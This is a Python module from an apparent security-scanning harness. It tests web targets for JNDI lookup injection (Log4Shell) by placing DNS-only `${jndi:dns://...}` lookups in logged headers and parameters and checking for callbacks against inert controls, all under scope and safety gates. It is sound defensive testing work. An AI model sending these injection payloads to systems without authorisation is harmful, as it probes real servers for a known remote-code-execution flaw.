"""
JNDI lookup injection leg (the Log4Shell class: CVE-2021-44228 and kin; CWE-917).

A vulnerable logger or expression evaluator expands `${jndi:<url>}` in a value it
handles, then performs the lookup. This leg places a lookup whose ONLY effect is a
DNS query: `${jndi:dns://<collaborator>:<udp port>/<token>}`. The JNDI DNS provider
sends one query for `<token>` to the collaborator's UDP recorder
(`harness/collaborator.py` `dns_endpoint`), which records the token and answers
NXDOMAIN. Nothing is fetched, no LDAP or RMI server exists, no object or class is
ever served, so the payload cannot load or execute code.

Confirmation is the collaborator's record of THIS attempt's attack token, nothing
else: a callback carrying a token from another attempt, or a name that is no
registered token, is never seen as a hit. Held control: every injection point is
also sent an inert value -- the same collaborator address and a fresh control token
with no lookup expression. A target that queries that control too resolves text it
was given, not a JNDI lookup, so the point does not confirm.

Injection points, bounded per request: the commonly logged headers
(`_LOGGED_HEADERS`, at most `max_headers`) and the captured query/body parameters
(at most `max_params`). Every probe is sent first, then ONE batched wait covers
their tokens (the command-injection leg's E3 batching).

Gates: an active leg (validators.active_enabled; passive-only forces it off); sends
go through the run's transport (scope, gate, budget, per-origin pacing and backoff).
Without a DNS-capable callback listener the target can reach, the leg sends nothing
and reports the reason as inconclusive, never a negative.
"""
from __future__ import annotations

from urllib.parse import urlsplit

import httpx

import harness.collaborator as _collab
from harness import global_throttle
from harness.models import Finding, HttpExchange
from harness.safety_gate import GatedAsyncClient, get_default_gate, SafetyGateBlocked
from .base import SentAnswer, Validator, ValidationResult, artifact_id_of
from .command_injection_validator import _wait_for_any
from .injection_targets import (PARTIAL_COVERAGE, coverage_note, mutate, param_targets,
                                replay_headers, select_targets, tested_inputs)

VULN_CLASS = "jndi_injection"
CWE = "CWE-917"
# Request headers web servers and frameworks commonly write to their logs.
_LOGGED_HEADERS = ("User-Agent", "Referer", "X-Forwarded-For", "X-Api-Version")
# Never overwritten: credentials, routing and framing are not log inputs to test.
_NEVER_INJECTED = frozenset({"authorization", "cookie", "host", "content-length",
                             "content-type", "transfer-encoding", "connection",
                             "proxy-authorization"})
_LOOPBACK = frozenset({"127.0.0.1", "localhost", "::1"})
HEADER = "header"


def lookup_payload(host: str, port: int, token: str) -> str:
    """The detection lookup: a DNS query for `token` sent to host:port."""
    return "${jndi:dns://%s:%d/%s}" % (host, port, token)


def inert_value(host: str, port: int, token: str) -> str:
    """The held control: the same address and a token, with no lookup expression."""
    return "dns://%s:%d/%s" % (host, port, token)


def callback_unavailable_reason(*, oob_enabled: bool, advertise_host: str | None,
                                target_url: str, records_dns: bool = True) -> str:
    """Why this leg cannot produce out-of-band evidence for `target_url`, or ''.
    A readiness reason: the leg sends nothing and the case stays open."""
    if not oob_enabled:
        return "callback probes are disabled by policy (validators.oob_callbacks_enabled)"
    if not advertise_host:
        return "no callback listener is configured"
    if not records_dns:
        return "the configured callback listener records no DNS lookups"
    target_host = (urlsplit(target_url).hostname or "").lower()
    if advertise_host.lower() in _LOOPBACK and target_host not in _LOOPBACK:
        return ("the loopback callback listener cannot be reached from a non-loopback "
                "target; configure collaborator.advertise_host and approved_origin")
    return ""


class JndiInjectionValidator(Validator):
    name = "jndi_injection"
    finding_classes = {"jndi_injection", "jndi injection", "jndi lookup injection",
                       "jndi_lookup_injection", "log4shell", "log4j", "log4j injection",
                       "log4j jndi injection", "cve-2021-44228"}
    active = True

    def __init__(self, *, allowed_hosts: list[str] | None = None, timeout: float = 10.0,
                 collaborator=None, run_context=None, oob_callbacks_enabled: bool = True,
                 max_headers: int = 4, max_params: int = 4):
        self.allowed_hosts = allowed_hosts or []
        self.timeout = timeout
        self._collab = collaborator
        self.oob_callbacks_enabled = bool(oob_callbacks_enabled)
        self.max_headers = max(0, min(int(max_headers), len(_LOGGED_HEADERS) + 1))
        self.max_params = max(0, int(max_params))
        self.run_context = run_context

    def collab(self):
        return _collab.resolve(self._collab)

    def _skip(self, why: str) -> ValidationResult:
        return ValidationResult(self.name, "skipped", VULN_CLASS, summary=why)

    def _unavailable(self, why: str) -> ValidationResult:
        return ValidationResult(self.name, "inconclusive", VULN_CLASS, confidence=0.0,
                                confirmed=False, summary=f"JNDI lookup check not run: {why}; "
                                                         f"not a negative result")

    def _points(self, finding: Finding, exchange: HttpExchange):
        """(points, coverage): the bounded (location, name) injection points."""
        named = (getattr(finding, "parameter_name", "") or "").strip()
        named_loc = (getattr(finding, "parameter_location", "") or "").strip().lower()
        headers: list[str] = []
        if named and named_loc == HEADER and named.lower() not in _NEVER_INJECTED:
            headers.append(named)
        headers += [h for h in _LOGGED_HEADERS if h.lower() != named.lower() or named_loc != HEADER]
        headers = headers[:self.max_headers]
        candidates = param_targets(exchange)
        if named and named_loc == HEADER:
            params = candidates[:self.max_params]
            coverage = "" if len(candidates) <= self.max_params else PARTIAL_COVERAGE
        else:
            params, coverage = select_targets(finding, candidates, self.max_params)
            if getattr(finding, "parameter_only", False):
                headers = []          # a per-parameter dispatch tests that input alone
        return [(HEADER, h) for h in headers] + list(params), coverage

    async def validate(self, finding: Finding, exchange: HttpExchange) -> ValidationResult:
        from harness.scope_lock import host_in_scope
        if self.allowed_hosts and not host_in_scope(exchange.url, self.allowed_hosts, active_mode=True):
            return self._skip("target origin is out of scope")
        points, coverage = self._points(finding, exchange)
        if not points:
            return self._skip("no header or parameter to place a lookup in")
        collab = self.collab() if self.oob_callbacks_enabled else None
        if collab is not None and _collab.listener_stopped(collab):
            return self._unavailable("callback listener is stopped")
        endpoint = getattr(collab, "dns_endpoint", None)
        reason = callback_unavailable_reason(
            oob_enabled=self.oob_callbacks_enabled, target_url=exchange.url,
            advertise_host=getattr(collab, "advertise_host", None) or (
                urlsplit(collab.url("x")).hostname if collab is not None else None),
            records_dns=endpoint is not None)
        if reason:
            return self._unavailable(reason)
        try:
            dns_host, dns_port = endpoint()
        except OSError as e:
            return self._unavailable(f"the DNS recorder could not start ({e.__class__.__name__})")

        method = (exchange.method or "GET").upper()
        base_headers = replay_headers(exchange)
        session_ref = None
        if self.run_context is not None:
            from .transport import bind_session
            session_ref, base_headers = bind_session(self.run_context, base_headers)
        unsent: list[tuple[str, str]] = []
        sends = 0

        def request_for(loc: str, name: str, value: str):
            headers = dict(base_headers)
            url, body = exchange.url, exchange.request_body or ""
            if loc == HEADER:
                for key in [k for k in headers if k.lower() == name.lower()]:
                    del headers[key]
                headers[name] = value
            else:
                url, body = mutate(exchange, loc, name, value)
            return url, headers, body

        async def send(url: str, headers: dict, body: str, label: str):
            """("ok", text) when answered; otherwise recorded in `unsent` and the
            state is "refused" (scope, gate or budget), "error" (may have been
            delivered: still waited on) or "failed" (a standalone transport error)."""
            nonlocal sends
            sends += 1
            if self.run_context is not None:
                from harness.run_context import TypedRequest
                outcome = await self.run_context.executor().execute(
                    TypedRequest(method, url, headers=headers, body=body or None),
                    capability=self.name, session_ref=session_ref,
                    case_ref=finding.finding_id or "", max_redirects=0)
                if not outcome.executed:
                    unsent.append(("blocked", f"{label}: refused ({outcome.outcome}"
                                   + (f": {outcome.error})" if outcome.error else ")")))
                    return "refused", ""
                if outcome.outcome == "error":
                    unsent.append(("error", f"{label}: {outcome.error or 'transport error'}"))
                    return "error", ""
                return SentAnswer(("ok", outcome.body or ""), outcome.artifact_id)
            try:
                await global_throttle.acquire()
                async with GatedAsyncClient(get_default_gate(), self.name, timeout=self.timeout,
                                            follow_redirects=False, verify=False) as client:
                    resp = await client.request(method, url, headers=headers or None,
                                                content=body or None)
            except SafetyGateBlocked as e:
                unsent.append(("blocked", f"{label}: refused ({e.decision.reason})"))
                return "refused", ""
            except httpx.HTTPError as e:
                unsent.append(("error", f"{label}: {e.__class__.__name__}"))
                return "failed", ""
            return SentAnswer(("ok", resp.text), artifact_id_of(resp))

        # Every probe first -- per point the lookup, then its inert control, each
        # with its own token -- then one wait for the attack tokens.
        probes: dict[str, tuple[str, str, object, str, object]] = {}
        refused = False
        for loc, name in points:
            attack_token, control_token = collab.token(), collab.token()
            where = f"{loc} {name!r}"
            url, headers, body = request_for(loc, name, lookup_payload(dns_host, dns_port, attack_token))
            attack = await send(url, headers, body, f"lookup via {where}")
            if attack[0] == "refused":
                refused = True
                break
            url, headers, body = request_for(loc, name, inert_value(dns_host, dns_port, control_token))
            control = await send(url, headers, body, f"inert control via {where}")
            if attack[0] != "failed":
                probes[attack_token] = (loc, name, attack, control_token, control)
            if control[0] == "refused":
                refused = True
                break

        def incomplete() -> ValidationResult:
            answered = sends - len(unsent)
            blocked = any(kind == "blocked" for kind, _ in unsent)
            return ValidationResult(
                self.name, "blocked" if blocked and not answered else "inconclusive", VULN_CLASS,
                confidence=0.0, confirmed=False,
                summary=f"JNDI lookup check incomplete: {len(unsent)} of {sends} send(s) got no "
                        f"response ({'; '.join(w for _, w in unsent[:4])}); not a negative result",
                evidence=f"Placed a DNS-only JNDI lookup in {len(points)} point(s); {answered} "
                         f"answered send(s) drew no attributable lookup, but a send that never "
                         f"reached the target cannot call back.")

        remaining = list(probes)
        hit = await _wait_for_any(collab, remaining, self.timeout) if remaining else None
        resolved_inert: list[str] = []
        while hit is not None:
            loc, name, attack, control_token, control = probes[hit]
            where = f"{loc} {name!r}"
            if control[0] != "ok":
                resolved_inert.append(f"{where}: its inert control got no response")
            elif await _wait_for_any(collab, [control_token], min(2.0, self.timeout)):
                resolved_inert.append(f"{where}: the inert control was looked up too")
            else:
                proof = await self._proof(exchange, base_headers, attack, control, send)
                return ValidationResult(
                    self.name, "confirmed", VULN_CLASS, confidence=0.95, confirmed=True,
                    summary=f"JNDI lookup injection ({CWE}) confirmed: a ${{jndi:...}} lookup "
                            f"placed in the {where} was evaluated by the server.",
                    evidence=f"Placed `${{jndi:dns://<collaborator>/<token>}}` in the {where}; the "
                             f"collaborator recorded a DNS query for that attempt's unique token. "
                             f"The same request with an inert value (the address and a fresh "
                             f"token, no lookup expression) drew no query. The lookup causes only "
                             f"a DNS query; nothing is served or loaded.",
                    tested_parameters=tested_inputs(finding, [p for p in points if p[0] != HEADER]),
                ).with_artifacts(**proof)
            remaining.remove(hit)
            hit = await _wait_for_any(collab, remaining, 0.05) if remaining else None
        if resolved_inert:
            return ValidationResult(
                self.name, "inconclusive", VULN_CLASS, confidence=0.0, confirmed=False,
                summary="JNDI lookup check inconclusive: a lookup token was queried but its "
                        "held control did not hold; not a confirmation",
                evidence="; ".join(resolved_inert[:4]) + ". A target that queries a value "
                         "without a lookup expression resolves text, which a JNDI lookup does "
                         "not explain.")
        if unsent or refused:
            return incomplete()
        unavailable = _collab.unavailable_result(collab, exchange.url, self.name, VULN_CLASS)
        if unavailable is not None:
            return unavailable
        return ValidationResult(
            self.name, "not_confirmed", VULN_CLASS, confidence=0.0, confirmed=False,
            summary="No JNDI lookup observed -- the tested headers and parameters do not "
                    "appear to be evaluated by a JNDI-capable logger",
            evidence=f"Placed a DNS-only lookup in {len(points)} point(s); no DNS query for any "
                     f"attempt token within one wait of {self.timeout:g} s."
                     + coverage_note(coverage, finding),
            control_outcome=coverage, tested_parameters=tested_inputs(
                finding, [p for p in points if p[0] != HEADER]))

    async def _proof(self, exchange: HttpExchange, headers: dict, attack, control, send) -> dict:
        """Ticket 6 proof exchanges: the hit lookup, its inert control and the
        captured request replayed last (baseline). Outside a run only the attack."""
        if self.run_context is None:
            return {"attack": attack}
        baseline = await send(exchange.url, dict(headers), exchange.request_body or "",
                              "proof baseline")
        return {"baseline": baseline, "attack": attack, "controls": [control]}
